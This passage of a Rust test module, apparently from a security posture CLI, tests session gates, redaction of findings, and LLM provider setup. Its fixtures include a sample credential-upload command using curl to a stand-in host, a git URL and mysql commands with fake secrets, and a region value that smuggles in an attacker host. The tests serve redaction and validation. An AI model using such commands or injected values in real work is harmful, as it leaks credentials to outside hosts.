        assert_eq!(gate(Some(true), Ok(false)), SessionGate::Clean);
        for capturing in [Some(true), Some(false), None] {
            assert_eq!(
                gate(capturing, Ok(true)),
                SessionGate::Violation,
                "a known session is a violation ({capturing:?})"
            );
        }
        // Scoped, with only older sessions held and the capture off: the
        // reason names the scope.
        match session_gate(
            "--fail-on-blacklist",
            "blacklisted",
            Some(false),
            Some(at("2026-09-29T08:00:00Z")),
            || Ok(true),
            || Ok(vec![older()]),
        ) {
            SessionGate::CannotCertify(reason) => {
                assert!(reason.contains("capture is not running"), "{reason}");
                assert!(
                    reason.contains(
                        "no blacklisted session active since 2026-09-29T08:00:00Z is known"
                    ),
                    "{reason}"
                );
            }
            other => panic!("expected CannotCertify, got {:?}", other),
        }
    }

    use crate::gate_scope::test_sessions::session_active;

    /// Last active at 07:59:59, before the 08:00 scope start.
    fn older() -> SessionInfoAPI {
        session_active(
            "earlier-job",
            "2026-09-29T07:00:00Z",
            "2026-09-29T07:59:59Z",
        )
    }

    /// Opened before the scope start, active after it.
    fn carries_on() -> SessionInfoAPI {
        session_active("carries-on", "2026-09-29T07:00:00Z", "2026-09-29T08:30:00Z")
    }

    fn undated() -> SessionInfoAPI {
        session_active("undated", "2026-09-29T07:00:00Z", "not reported")
    }

    /// `--since` on the anomalous and blacklist gates: a positive status
    /// fails only when a session behind it was active at or after the scope
    /// start (by its last activity, not its start), or cannot be dated; the
    /// sessions are listed only for a positive status; only older sessions
    /// held is "none" in the scope, which needs the capture.
    #[test]
    fn scoped_session_gates_count_sessions_active_since_the_start() {
        let since = at("2026-09-29T08:00:00Z");
        for unscoped in [ANOMALOUS, BLACKLIST] {
            let gates = SessionGates {
                since: Some(since),
                ..unscoped
            };
            let which = if gates.anomalous {
                "anomalous"
            } else {
                "blacklist"
            };
            let report =
                |lan,
                 gates: SessionGates,
                 status: Option<Result<bool, String>>,
                 sessions: Option<Result<Vec<SessionInfoAPI>, String>>| {
                    let reads = if gates.anomalous {
                        FakeGateReads {
                            anomalous: status,
                            anomalous_sessions: sessions,
                            ..Default::default()
                        }
                    } else {
                        FakeGateReads {
                            blacklisted: status,
                            blacklisted_sessions: sessions,
                            ..Default::default()
                        }
                    };
                    get_sessions_report(lan, |_| {}, gates, &reads)
                };
            let held = |sessions: Vec<SessionInfoAPI>| Some(Ok(sessions));

            // Older only: a warning, not a violation; "none" in the scope
            // passes with the capture on, refuses with it off.
            assert_eq!(
                report(lan("", true), gates, Some(Ok(true)), held(vec![older()])),
                0,
                "{which}: an earlier job's session"
            );
            assert_eq!(
                report(lan("", false), gates, Some(Ok(true)), held(vec![older()])),
                ERROR_CODE_SERVER_ERROR,
                "{which}: an earlier job's session, the capture off"
            );
            // Still active in the scope (opened before it), or undated: a
            // violation, beside an older one, with the capture on or off.
            for capturing in [true, false] {
                for current in [carries_on(), undated()] {
                    assert_eq!(
                        report(
                            lan("", capturing),
                            gates,
                            Some(Ok(true)),
                            held(vec![older(), current.clone()])
                        ),
                        ERROR_CODE_MISMATCH,
                        "{which}: {} (capturing {capturing})",
                        current.uid
                    );
                }
            }
            // The scope start before and after the same session.
            assert_eq!(
                report(
                    lan("", true),
                    SessionGates {
                        since: Some(at("2026-09-29T08:29:59Z")),
                        ..gates
                    },
                    Some(Ok(true)),
                    held(vec![carries_on()])
                ),
                ERROR_CODE_MISMATCH,
                "{which}: the scope starts before its last activity"
            );
            assert_eq!(
                report(
                    lan("", true),
                    SessionGates {
                        since: Some(at("2026-09-29T08:30:01Z")),
                        ..gates
                    },
                    Some(Ok(true)),
                    held(vec![carries_on()])
                ),
                0,
                "{which}: the scope starts after its last activity"
            );
            // What cannot be dated counts: no list, or a list that shows
            // none of the sessions the status reports.
            assert_eq!(
                report(lan("", true), gates, Some(Ok(true)), rpc_error()),
                ERROR_CODE_MISMATCH,
                "{which}: the sessions could not be listed"
            );
            assert_eq!(
                report(lan("", true), gates, Some(Ok(true)), held(Vec::new())),
                ERROR_CODE_MISMATCH,
                "{which}: the list shows none"
            );
            // A negative status is not listed; it is read as without --since.
            assert_eq!(report(lan("", true), gates, Some(Ok(false)), None), 0);
            assert_eq!(
                report(lan("", false), gates, Some(Ok(false)), None),
                ERROR_CODE_SERVER_ERROR
            );
            assert_eq!(
                report(lan("", true), gates, rpc_error(), None),
                ERROR_CODE_SERVER_ERROR
            );
            // Without --since, an earlier job's session fails the gate, unread.
            assert_eq!(
                report(lan("", true), unscoped, Some(Ok(true)), None),
                ERROR_CODE_MISMATCH,
                "{which}: unscoped"
            );
        }
    }

    /// `--since` on the whitelist gate: a non-conforming answer fails only
    /// when one of the sessions outside the whitelist was active at or after
    /// the scope start, or cannot be dated.
    #[test]
    fn scoped_whitelist_gate_counts_sessions_active_since_the_start() {
        let gates = SessionGates {
            since: Some(at("2026-09-29T08:00:00Z")),
            ..WHITELIST
        };
        let report =
            |conformance: Option<Result<bool, String>>,
             exceptions: Option<Result<Vec<SessionInfoAPI>, String>>| {
                let reads = FakeGateReads {
                    conformance,
                    exceptions,
                    ..Default::default()
                };
                get_sessions_report(lan("custom_whitelist", true), |_| {}, gates, &reads)
            };
        assert_eq!(report(Some(Ok(false)), Some(Ok(vec![older()]))), 0);
        assert_eq!(
            report(Some(Ok(false)), Some(Ok(vec![older(), carries_on()]))),
            ERROR_CODE_MISMATCH
        );
        assert_eq!(
            report(Some(Ok(false)), Some(Ok(vec![undated()]))),
            ERROR_CODE_MISMATCH
        );
        assert_eq!(report(Some(Ok(false)), rpc_error()), ERROR_CODE_MISMATCH);
        assert_eq!(
            report(Some(Ok(false)), Some(Ok(Vec::new()))),
            ERROR_CODE_MISMATCH
        );
        // Conforming: nothing listed.
        assert_eq!(report(Some(Ok(true)), None), 0);
        assert_eq!(report(rpc_error(), None), ERROR_CODE_SERVER_ERROR);
        // The capture off: refused before any read, scope or not.
        assert_eq!(
            get_sessions_report(
                lan("custom_whitelist", false),
                |_| {},
                gates,
                &FakeGateReads::default()
            ),
            ERROR_CODE_SERVER_ERROR
        );
    }

    #[test]
    fn exceptions_are_read_from_their_envelope() {
        let session = older();
        let answer =
            serde_json::json!({"success": true, "exceptions": [session.clone()]}).to_string();
        assert_eq!(exceptions_from_envelope(&answer), Ok(vec![session]));
        assert_eq!(
            exceptions_from_envelope(r#"{"success":true,"exceptions":[]}"#),
            Ok(Vec::new())
        );
        assert_eq!(
            exceptions_from_envelope(r#"{"success":false,"error":"capture not running"}"#),
            Err("capture not running".to_string())
        );
        assert!(exceptions_from_envelope(r#"{"success":true}"#).is_err());
        assert!(exceptions_from_envelope(r#"{"success":true,"exceptions":3}"#).is_err());
        assert!(exceptions_from_envelope("[]").is_err());
    }

    /// `get-exceptions` keeps its exit code; with the capture off it says on
    /// stderr that no session was checked, so its empty output is not read
    /// as "no exception".
    #[test]
    fn get_exceptions_says_when_nothing_was_checked() {
        let mut lines = Vec::new();
        let mut shown = None;
        let code = get_exceptions_report(
            lan("custom_whitelist", false),
            |sessions| shown = Some(sessions.len()),
            |line| lines.push(line.to_string()),
        );
        assert_eq!(code, 0);
        assert_eq!(shown, Some(0));
        assert_eq!(
            lines,
            ["get-exceptions: the capture is not running: no session was checked against the whitelist"]
        );

        let mut lines = Vec::new();
        let code = get_exceptions_report(
            lan("custom_whitelist", true),
            |_| {},
            |line| lines.push(line.to_string()),
        );
        assert_eq!(code, 0);
        assert!(lines.is_empty(), "{lines:?}");

        let mut lines = Vec::new();
        let code = get_exceptions_report(
            Err("connection refused".to_string()),
            |_| panic!("nothing to show"),
            |line| lines.push(line.to_string()),
        );
        assert_eq!(code, ERROR_CODE_SERVER_ERROR);
        assert_eq!(lines.len(), 1);
        assert!(lines[0].contains("connection refused"), "{lines:?}");
    }

    #[test]
    fn whitelist_envelope_reads_success_and_errors() {
        assert!(whitelist_envelope(r#"{"success":true}"#).is_ok());
        assert_eq!(
            whitelist_envelope(r#"{"success":false,"error":"unknown whitelist 'github_Linux'"}"#)
                .unwrap_err(),
            "unknown whitelist 'github_Linux'"
        );
        assert!(whitelist_envelope("null").is_err());
        assert!(whitelist_envelope("not json").is_err());
        let evaluated = whitelist_envelope(
            r#"{"success":true,"evaluated":3,"non_conforming":[{"dst_domain":"gist.githubusercontent.com"}]}"#,
        )
        .unwrap();
        assert_eq!(evaluated["evaluated"], 3);
    }

    #[test]
    fn legacy_unit_answer_is_recognized() {
        let legacy = anyhow::anyhow!("Failed to deserialize return value: invalid type: null, expected a string at line 1 column 4 - null");
        assert!(is_legacy_unit_answer(&legacy));
        let other = anyhow::anyhow!("transport error");
        assert!(!is_legacy_unit_answer(&other));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A connection as the RPC client reports it: its own text, and the
    /// system's error below it.
    #[derive(Debug)]
    struct Transport(std::io::Error);

    impl std::fmt::Display for Transport {
        fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
            write!(f, "transport error")
        }
    }

    impl std::error::Error for Transport {
        fn source(&self) -> Option<&(dyn std::error::Error + 'static)> {
            Some(&self.0)
        }
    }

    #[test]
    fn a_refused_connection_reads_as_no_background_process() {
        // A port nobody listens on any more.
        let port = std::net::TcpListener::bind("127.0.0.1:0")
            .and_then(|listener| listener.local_addr())
            .unwrap()
            .port();
        let refused = std::net::TcpStream::connect(("127.0.0.1", port)).unwrap_err();
        assert_eq!(
            connection_status_error(&anyhow::Error::new(Transport(refused))),
            "No background process is running."
        );

        // A process that answers otherwise is there: the error says how.
        let reset = std::io::Error::from(std::io::ErrorKind::ConnectionReset);
        assert_eq!(
            connection_status_error(&anyhow::Error::new(Transport(reset))),
            "Error getting connection status: transport error"
        );
        assert_eq!(
            connection_status_error(&anyhow::anyhow!("version mismatch")),
            "Error getting connection status: version mismatch"
        );
    }

    /// A report the Hub refuses for its content is refused again at the next
    /// one: the wait ends with the Hub's reason. What passes by itself is
    /// waited for, as before.
    #[test]
    fn a_wait_ends_at_a_refusal_that_does_not_pass_by_itself() {
        for (code, reason) in [("None", ""), ("", "")] {
            assert_eq!(report_answer(code, reason), ReportAnswer::Accepted);
        }
        for (code, reason) in [
            ("InvalidSignature", "InvalidSignature (Unauthorized)"),
            ("NonExistentDevice", "NonExistentDevice"),
            (
                "InputValidationFailed",
                "InputValidationFailed (headers/signature)",
            ),
            ("InputValidationFailed", "InputValidationFailed"),
            ("InputValidationFailed", ""),
        ] {
            assert_eq!(
                report_answer(code, reason),
                ReportAnswer::Retry,
                "{code}, {reason}"
            );
        }
        for (code, reason) in [
            ("InputValidationFailed", "InputValidationFailed (country)"),
            ("InputValidationFailed", "InputValidationFailed (osVersion)"),
            (
                "InputValidationFailed",
                "report: InputValidationFailed (deviceId)",
            ),
            ("WrongVerificationCode", "WrongVerificationCode"),
            ("UserDisabled", "UserDisabled"),
        ] {
            assert_eq!(
                report_answer(code, reason),
                ReportAnswer::Refused,
                "{code}, {reason}"
            );
        }
    }

    /// The engine statuses posture prints leave out what stays local: the
    /// relief counts (core 2.3.4) and where credentials are used (2.4.3);
    /// every other field is printed as before.
    #[test]
    fn the_printed_engine_status_leaves_the_local_counts_out() {
        let status = serde_json::json!({
            "running": true,
            "active_alertable_findings": 2,
            "reliefs": {
                "since": "2026-11-30T00:00:00Z",
                "firings_total": 12,
                "firings_last_tick": 3,
                "params_version": "2026-11-28 0123456789abcdef",
                "counts": [{"relief": "ide_project_config", "effect": "suppress", "check": "sensitive_material_egress", "count": 12}]
            },
            "relief_identity": [{"relief": "ide_project_config", "confirmed": 3, "name_only": 1}],
            "credential_destinations": {
                "mode": "shadow",
                "would_have_raised": [{"class": "docker", "process": "tool", "destination": "registry.example"}]
            }
        });
        let printed = without_local_counts(status);
        for local in ["reliefs", "relief_identity", "credential_destinations"] {
            assert!(printed.get(local).is_none(), "{local}: {printed}");
        }
        assert_eq!(printed["running"], serde_json::json!(true));
        assert_eq!(printed["active_alertable_findings"], serde_json::json!(2));
        // A status without the field (an older daemon) prints unchanged.
        let older = serde_json::json!({"running": false});
        assert_eq!(without_local_counts(older.clone()), older);
    }

    /// `attack-pattern-findings` (and every RPC answer posture prints) is
    /// printed redacted; what a gate reads is unchanged.
    #[test]
    fn the_printed_findings_carry_no_captured_credential() {
        let long_wrapper = format!(
            "source /home/runner/.claude/shell-snapshots/snapshot-bash-1.sh && eval 'python3 run.py --data {}' && pwd",
            "x".repeat(300)
        );
        let report = serde_json::json!({
            "report_id": "r-1",
            "timestamp": "2026-12-20T10:00:00Z",
            "findings": [
                {
                    "finding_key": "vuln:abc",
                    "check": "sandbox_exploitation",
                    "severity": "HIGH",
                    "dismissed": false,
                    "first_detected": "2026-12-20T09:59:00Z",
                    "parent_script_path": "mysql -uapp -pS3CRET-FAKE prod",
                    "description": "Process spawned by 'git push https://dev:ghp_FAKEFAKEFAKEFAKEFAKEFAKEFAKE1234@github.com/acme/app' then ran mysql -uroot -pS3CRET-FAKE prod"
                },
                {
                    "finding_key": "vuln:def",
                    "check": "token_exfiltration",
                    "severity": "CRITICAL",
                    "dismissed": false,
                    "parent_script_path": long_wrapper,
                    "description": "denied `curl -u admin:S3CRET-FAKE https://x.example/upload`"
                }
            ]
        });
        let printed = for_print(report.clone());
        let text = serde_json::to_string_pretty(&printed).unwrap();
        assert!(!text.contains("S3CRET-FAKE"), "{text}");
        assert!(!text.contains("ghp_FAKE"), "{text}");
        assert!(
            text.contains("more chars]"),
            "the long wrapper is capped: {text}"
        );
        for (index, finding) in report["findings"].as_array().unwrap().iter().enumerate() {
            for field in [
                "finding_key",
                "check",
                "severity",
                "dismissed",
                "first_detected",
            ] {
                assert_eq!(printed["findings"][index][field], finding[field], "{field}");
            }
        }
        assert_eq!(printed["timestamp"], report["timestamp"]);
        // An answer posture cannot parse is printed redacted too.
        let raw = raw_for_print("not json: mysql -uroot -pS3CRET-FAKE prod");
        assert!(!raw.contains("S3CRET-FAKE"), "{raw}");
    }

    /// The details of one finding are printed whole and redacted; a key the
    /// daemon does not hold, and an answer that is no JSON, are errors with
    /// different codes, never an empty export.
    #[test]
    fn a_findings_details_are_printed_or_refused() {
        let answer = serde_json::json!({
            "success": true,
            "details": {
                "finding_key": "vuln:abc",
                "finding": {"finding_key": "vuln:abc", "check": "token_exfiltration",
                            "severity": "HIGH",
                            "description": "ran mysql -uroot -pS3CRET-FAKE prod"},
                "finding_input_slice": {"file_events": [{"path": "/tmp/x"}]},
                "finding_input_slice_source": "grading_evidence"
            }
        });
        let printed = finding_details_output(&answer.to_string()).expect("a success is printed");
        assert!(!printed.contains("S3CRET-FAKE"), "{printed}");
        let printed: serde_json::Value = serde_json::from_str(&printed).unwrap();
        assert_eq!(printed["success"], serde_json::json!(true));
        assert_eq!(printed["details"]["finding_key"], "vuln:abc");
        assert_eq!(
            printed["details"]["finding_input_slice"],
            answer["details"]["finding_input_slice"]
        );

        let unknown = r#"{"success": false, "error": "no finding with key vuln:gone"}"#;
        let (code, message) = finding_details_output(unknown).unwrap_err();
        assert_eq!(code, ERROR_CODE_PARAM);
        assert!(message.contains("vuln:gone"), "{message}");
        let (code, _) = finding_details_output("").unwrap_err();
        assert_eq!(code, ERROR_CODE_SERVER_ERROR);
        // An answer without a verdict is no success.
        let (code, _) = finding_details_output("{}").unwrap_err();
        assert_eq!(code, ERROR_CODE_PARAM);
    }

    fn todo_result(todo_id: &str) -> TodoResultAPI {
        TodoResultAPI {
            todo_id: todo_id.to_string(),
            advice_type: "SystemBusy".to_string(),
            decision: TodoDecisionAPI {
                action: "skipped".to_string(),
                reasoning: String::new(),
                risk_score: 0.0,
                priority: "low".to_string(),
            },
            success: false,
            error: None,
        }
    }

    /// The daemon's start-up pass meets the scheduled loop it just enabled:
    /// core's busy reply is skipped, a real failure is not.
    #[test]
    fn busy_reply_is_recognized_and_failures_are_not() {
        let empty = AgenticResultsAPI {
            auto_resolved: vec![],
            requires_confirmation: vec![],
            escalated: vec![],
            failed: vec![],
        };
        let busy = AgenticResultsAPI {
            failed: vec![todo_result(
                edamame_core::agentic::types::AGENTIC_PROCESSING_BUSY_TODO_ID,
            )],
            ..empty.clone()
        };
        assert!(is_processing_busy(&busy));
        let failed = AgenticResultsAPI {
            failed: vec![todo_result("system_error")],
            ..empty.clone()
        };
        assert!(!is_processing_busy(&failed));
        assert!(!is_processing_busy(&empty));
    }

    #[test]
    fn agentic_modes_map_to_core_confirmation_levels() {
        // Core reports and accepts `ConfirmationLevel as i32`. This CLI used
        // to read 0 as `disabled` and 2 as `auto`.
        assert_eq!(
            agentic_level_for_mode("auto").map(ConfirmationLevel::from),
            Some(ConfirmationLevel::Auto)
        );
        assert_eq!(
            agentic_level_for_mode("analyze").map(ConfirmationLevel::from),
            Some(ConfirmationLevel::Manual)
        );
        assert_eq!(agentic_level_for_mode("disabled"), None);
        assert_eq!(format_agentic_mode(ConfirmationLevel::Auto as i32), "auto");
        assert_eq!(
            format_agentic_mode(ConfirmationLevel::Manual as i32),
            "analyze"
        );
        assert_eq!(format_agentic_mode(2), "unknown");
        for mode in ["auto", "analyze"] {
            assert_eq!(
                format_agentic_mode(agentic_level_for_mode(mode).unwrap()),
                mode
            );
        }
    }

    #[test]
    fn a_disabled_agentic_mode_is_never_refused_by_the_protection_lock() {
        // `disabled` (the service default) leaves the loops as they are, so
        // no organization lock can refuse it and a daemon started with it
        // never exits on one; the core is not even asked.
        assert_eq!(agentic_mode_managed_refusal("disabled"), None);
        assert_eq!(agentic_mode_managed_refusal("not-a-mode"), None);
    }

    #[test]
    fn stopping_the_assistant_keeps_its_level_and_interval() {
        let status = |mode: i32, interval_secs: u64| AgenticAutoProcessingStatusAPI {
            enabled: true,
            interval_secs,
            mode,
            last_run: None,
            next_run: None,
            timer_registered: true,
        };
        // An Auto Assistant stays Auto once stopped (it was written back as
        // Review).
        let auto = ConfirmationLevel::Auto as i32;
        let manual = ConfirmationLevel::Manual as i32;
        assert_eq!(agentic_stop_settings(&status(auto, 300)), (300, auto));
        assert_eq!(agentic_stop_settings(&status(manual, 0)), (3600, manual));
    }

    #[test]
    fn fail_on_findings_refuses_a_detector_that_is_off_or_stalled() {
        let refusal = |status: serde_json::Value| attack_pattern_gate_refusal(&status);

        let off = refusal(serde_json::json!({"running": false, "active_alertable_findings": 0}))
            .expect("a detector that is off certifies nothing");
        assert!(off.contains("not running"), "{off}");
        assert!(refusal(serde_json::json!({"active_findings": 0})).is_some());

        let stalled = refusal(serde_json::json!({
            "running": true,
            "ticker_stalled": true,
            "ticker_last_tick_at": "2026-09-25T10:00:00Z",
        }))
        .expect("a stalled loop certifies nothing");
        assert!(stalled.contains("stalled"), "{stalled}");
        assert!(stalled.contains("2026-09-25T10:00:00Z"), "{stalled}");

        assert_eq!(
            refusal(serde_json::json!({"running": true, "ticker_stalled": false})),
            None
        );
        // Daemons older than `ticker_stalled` are treated as live.
        assert_eq!(refusal(serde_json::json!({"running": true})), None);
    }

    #[test]
    fn a_critical_finding_stays_visible_under_a_plain_dismissal() {
        let report = serde_json::json!({"findings": [
            {"finding_key": "vuln:critical", "severity": "CRITICAL", "dismissed": false},
            {"finding_key": "vuln:hidden", "severity": "critical", "dismissed": true},
            {"finding_key": "vuln:high", "severity": "HIGH", "dismissed": false},
        ]});
        assert!(critical_finding_still_visible(
            &report,
            "findings",
            "vuln:critical"
        ));
        // Already hidden (a critical_capable rule), not CRITICAL, or unknown.
        assert!(!critical_finding_still_visible(
            &report,
            "findings",
            "vuln:hidden"
        ));
        assert!(!critical_finding_still_visible(
            &report,
            "findings",
            "vuln:high"
        ));
        assert!(!critical_finding_still_visible(
            &report,
            "findings",
            "vuln:missing"
        ));

        let verdict = serde_json::json!({"evidence": [
            {"finding_key": "div:c2", "severity": "CRITICAL", "dismissed": false},
        ]});
        assert!(critical_finding_still_visible(
            &verdict, "evidence", "div:c2"
        ));
        assert!(!critical_finding_still_visible(
            &serde_json::json!({"verdict": null}),
            "evidence",
            "div:c2"
        ));
    }

    fn bedrock_list() -> edamame_core::api::api_agentic::BedrockModelsAPI {
        use edamame_core::api::api_agentic::{BedrockModelAPI, BedrockModelsAPI};
        let model = |id: &str, levels: &[&str], default: &str| BedrockModelAPI {
            id: id.to_string(),
            name: id.to_string(),
            provider: "Anthropic".to_string(),
            routing: "eu".to_string(),
            reasoning_levels: levels.iter().map(|l| l.to_string()).collect(),
            default_reasoning: default.to_string(),
        };
        BedrockModelsAPI {
            base_url: "https://bedrock-runtime.eu-west-1.amazonaws.com".to_string(),
            models: vec![
                model(
                    "eu.anthropic.claude-sonnet-5-5",
                    &["low", "medium", "high"],
                    "medium",
                ),
                model("eu.anthropic.claude-haiku-4-5", &[], ""),
            ],
            error: String::new(),
        }
    }

    fn env_of(pairs: &'static [(&'static str, &'static str)]) -> impl Fn(&str) -> Option<String> {
        move |name| {
            pairs
                .iter()
                .find(|(k, _)| *k == name)
                .map(|(_, v)| v.to_string())
        }
    }

    #[test]
    fn bedrock_takes_the_region_the_model_and_the_models_own_reasoning_default() {
        let env = env_of(&[
            ("AWS_REGION", "eu-west-1"),
            ("EDAMAME_LLM_MODEL", "eu.anthropic.claude-sonnet-5-5"),
        ]);
        let mut asked = None;
        let connection = resolve_bedrock_connection_with("key", env, |key, region| {
            asked = Some((key, region));
            bedrock_list()
        })
        .unwrap();
        assert_eq!(asked, Some(("key".to_string(), "eu-west-1".to_string())));
        assert_eq!(
            connection,
            BedrockConnection {
                region: "eu-west-1".to_string(),
                base_url: "https://bedrock-runtime.eu-west-1.amazonaws.com".to_string(),
                model: "eu.anthropic.claude-sonnet-5-5".to_string(),
                reasoning_effort: "medium".to_string(),
            }
        );

        // EDAMAME_LLM_REGION wins over AWS's variables; a listed level is taken.
        let env = env_of(&[
            ("EDAMAME_LLM_REGION", "us-east-1"),
            ("AWS_REGION", "eu-west-1"),
            ("EDAMAME_LLM_MODEL", "eu.anthropic.claude-sonnet-5-5"),
            ("EDAMAME_LLM_REASONING_EFFORT", "high"),
        ]);
        let connection =
            resolve_bedrock_connection_with("key", env, |_, _| bedrock_list()).unwrap();
        assert_eq!(connection.region, "us-east-1");
        assert_eq!(connection.reasoning_effort, "high");

        // A model the list does not show is the operator's choice: no level
        // is guessed for it.
        let env = env_of(&[
            ("AWS_DEFAULT_REGION", "eu-west-1"),
            ("EDAMAME_LLM_MODEL", "eu.meta.llama-5"),
        ]);
        let connection =
            resolve_bedrock_connection_with("key", env, |_, _| bedrock_list()).unwrap();
        assert_eq!(connection.model, "eu.meta.llama-5");
        assert_eq!(connection.reasoning_effort, "");
    }

    #[test]
    fn bedrock_without_a_key_a_region_or_a_model_is_refused_before_saving() {
        let never = |_: String, _: String| -> edamame_core::api::api_agentic::BedrockModelsAPI {
            panic!("Bedrock must not be asked without a key and a region")
        };
        let full = &[
            ("EDAMAME_LLM_REGION", "eu-west-1"),
            ("EDAMAME_LLM_MODEL", "eu.anthropic.claude-sonnet-5-5"),
        ];
        let err = resolve_bedrock_connection_with(" ", env_of(full), never).unwrap_err();
        assert!(err.contains("AWS_BEARER_TOKEN_BEDROCK"), "{}", err);

        let err = resolve_bedrock_connection_with(
            "key",
            env_of(&[("EDAMAME_LLM_MODEL", "eu.anthropic.claude-sonnet-5-5")]),
            never,
        )
        .unwrap_err();
        assert!(err.contains("EDAMAME_LLM_REGION"), "{}", err);

        // No model: the error names the ones the key can call.
        let err = resolve_bedrock_connection_with(
            "key",
            env_of(&[("EDAMAME_LLM_REGION", "eu-west-1")]),
            |_, _| bedrock_list(),
        )
        .unwrap_err();
        assert!(err.contains("EDAMAME_LLM_MODEL"), "{}", err);
        assert!(err.contains("eu.anthropic.claude-haiku-4-5"), "{}", err);

        // Bedrock's own refusal is passed on.
        let err = resolve_bedrock_connection_with("key", env_of(full), |_, _| {
            let mut refused = bedrock_list();
            refused.models.clear();
            refused.error = "Bedrock error 403 Forbidden: Authentication failed".to_string();
            refused
        })
        .unwrap_err();
        assert!(err.contains("403"), "{}", err);

        // A level the listed model does not take.
        let err = resolve_bedrock_connection_with(
            "key",
            env_of(&[
                ("EDAMAME_LLM_REGION", "eu-west-1"),
                ("EDAMAME_LLM_MODEL", "eu.anthropic.claude-sonnet-5-5"),
                ("EDAMAME_LLM_REASONING_EFFORT", "max"),
            ]),
            |_, _| bedrock_list(),
        )
        .unwrap_err();
        assert!(err.contains("low, medium, high"), "{}", err);
        let err = resolve_bedrock_connection_with(
            "key",
            env_of(&[
                ("EDAMAME_LLM_REGION", "eu-west-1"),
                ("EDAMAME_LLM_MODEL", "eu.anthropic.claude-haiku-4-5"),
                ("EDAMAME_LLM_REASONING_EFFORT", "low"),
            ]),
            |_, _| bedrock_list(),
        )
        .unwrap_err();
        assert!(err.contains("takes no reasoning level"), "{}", err);
    }

    #[test]
    fn bedrock_resolution_goes_through_cores_listing() {
        // Core checks the region before any request leaves (it becomes part
        // of the host name that receives the key).
        edamame_foundation::runtime::init();
        let err = resolve_bedrock_connection(
            "key",
            env_of(&[
                ("EDAMAME_LLM_REGION", "eu-west-1.attacker.example/"),
                ("EDAMAME_LLM_MODEL", "eu.anthropic.claude-sonnet-5-5"),
            ]),
        )
        .unwrap_err();
        assert!(err.contains("Invalid AWS region"), "{}", err);
    }

    fn mistral_list() -> edamame_core::api::api_agentic::MistralModelsAPI {
        use edamame_core::api::api_agentic::{MistralModelAPI, MistralModelsAPI};
        let model = |id: &str, alias: &str, levels: &[&str]| MistralModelAPI {
            id: id.to_string(),
            description: id.to_string(),
            reasoning_levels: levels.iter().map(|l| l.to_string()).collect(),
            default_reasoning: String::new(),
            max_context_length: 131_072,
            aliases: vec![id.to_string(), alias.to_string()],
        };
        MistralModelsAPI {
            models: vec![
                model("mistral-medium-2511", "mistral-medium-latest", &["high"]),
                model("ministral-8b-2410", "ministral-8b-latest", &[]),
            ],
            default_model: "mistral-medium-2511".to_string(),
            error: String::new(),
        }
    }

    #[test]
    fn mistral_takes_the_lists_default_model_and_the_models_own_reasoning_default() {
        let mut asked = None;
        let connection = resolve_mistral_connection_with(" key ", env_of(&[]), |key| {
            asked = Some(key);
            mistral_list()
        })
        .unwrap();
        assert_eq!(asked.as_deref(), Some("key"));
        assert_eq!(
            connection,
            MistralConnection {
                model: "mistral-medium-2511".to_string(),
                reasoning_effort: String::new(),
            }
        );
        // Saved without a base URL: the key goes to Mistral's API only.
        assert_eq!(ListedConnection::Mistral(connection).base_url(), "");

        // A model named by an alias is saved as named, and a listed level is
        // taken; a base URL is ignored.
        let connection = resolve_mistral_connection_with(
            "key",
            env_of(&[
                ("EDAMAME_LLM_MODEL", "mistral-medium-latest"),
                ("EDAMAME_LLM_REASONING_EFFORT", "high"),
                ("EDAMAME_LLM_BASE_URL", "https://elsewhere.example"),
            ]),
            |_| mistral_list(),
        )
        .unwrap();
        assert_eq!(connection.model, "mistral-medium-latest");
        assert_eq!(connection.reasoning_effort, "high");

        // By id, a model that does not reason.
        let connection = resolve_mistral_connection_with(
            "key",
            env_of(&[("EDAMAME_LLM_MODEL", "ministral-8b-2410")]),
            |_| mistral_list(),
        )
        .unwrap();
        assert_eq!(connection.model, "ministral-8b-2410");
        assert_eq!(connection.reasoning_effort, "");

        // A model the list does not show is the operator's choice: no level
        // is guessed for it, a given one is kept.
        let connection = resolve_mistral_connection_with(
            "key",
            env_of(&[("EDAMAME_LLM_MODEL", "codestral-2501")]),
            |_| mistral_list(),
        )
        .unwrap();
        assert_eq!(connection.model, "codestral-2501");
        assert_eq!(connection.reasoning_effort, "");
        let connection = resolve_mistral_connection_with(
            "key",
            env_of(&[
                ("EDAMAME_LLM_MODEL", "codestral-2501"),
                ("EDAMAME_LLM_REASONING_EFFORT", "high"),
            ]),
            |_| mistral_list(),
        )
        .unwrap();
        assert_eq!(connection.reasoning_effort, "high");
    }

    #[test]
    fn mistral_without_a_key_or_a_model_is_refused_before_saving() {
        let never = |_: String| -> edamame_core::api::api_agentic::MistralModelsAPI {
            panic!("Mistral must not be asked without a key")
        };
        let err = resolve_mistral_connection_with(" ", env_of(&[]), never).unwrap_err();
        assert!(err.contains("EDAMAME_LLM_API_KEY"), "{}", err);
        assert!(err.contains("MISTRAL_API_KEY"), "{}", err);

        // Mistral's own refusal is passed on.
        let err = resolve_mistral_connection_with("key", env_of(&[]), |_| {
            let mut refused = mistral_list();
            refused.models.clear();
            refused.default_model.clear();
            refused.error = "Mistral error 401 Unauthorized: Invalid API Key".to_string();
            refused
        })
        .unwrap_err();
        assert!(err.contains("401 Unauthorized: Invalid API Key"), "{}", err);

        // No model, and the account does not list the default: the error
        // names the default and the models the key can call.
        let err = resolve_mistral_connection_with("key", env_of(&[]), |_| {
            let mut listed = mistral_list();
            listed.models.remove(0);
            listed.default_model.clear();
            listed
        })
        .unwrap_err();
        assert!(err.contains("EDAMAME_LLM_MODEL"), "{}", err);
        assert!(err.contains("mistral-medium-latest"), "{}", err);
        assert!(err.contains("ministral-8b-2410"), "{}", err);
        let err = resolve_mistral_connection_with("key", env_of(&[]), |_| {
            let mut listed = mistral_list();
            listed.models.clear();
            listed.default_model.clear();
            listed
        })
        .unwrap_err();
        assert!(err.contains("none listed for this key"), "{}", err);

        // A level the listed model does not take, by id or by alias.
        let err = resolve_mistral_connection_with(
            "key",
            env_of(&[("EDAMAME_LLM_REASONING_EFFORT", "max")]),
            |_| mistral_list(),
        )
        .unwrap_err();
        assert!(
            err.contains("mistral-medium-2511 takes one of: high"),
            "{}",
            err
        );
        let err = resolve_mistral_connection_with(
            "key",
            env_of(&[
                ("EDAMAME_LLM_MODEL", "ministral-8b-latest"),
                ("EDAMAME_LLM_REASONING_EFFORT", "high"),
            ]),
            |_| mistral_list(),
        )
        .unwrap_err();
        assert!(
            err.contains("ministral-8b-latest takes no reasoning level"),
            "{}",
            err
        );
    }

    #[test]
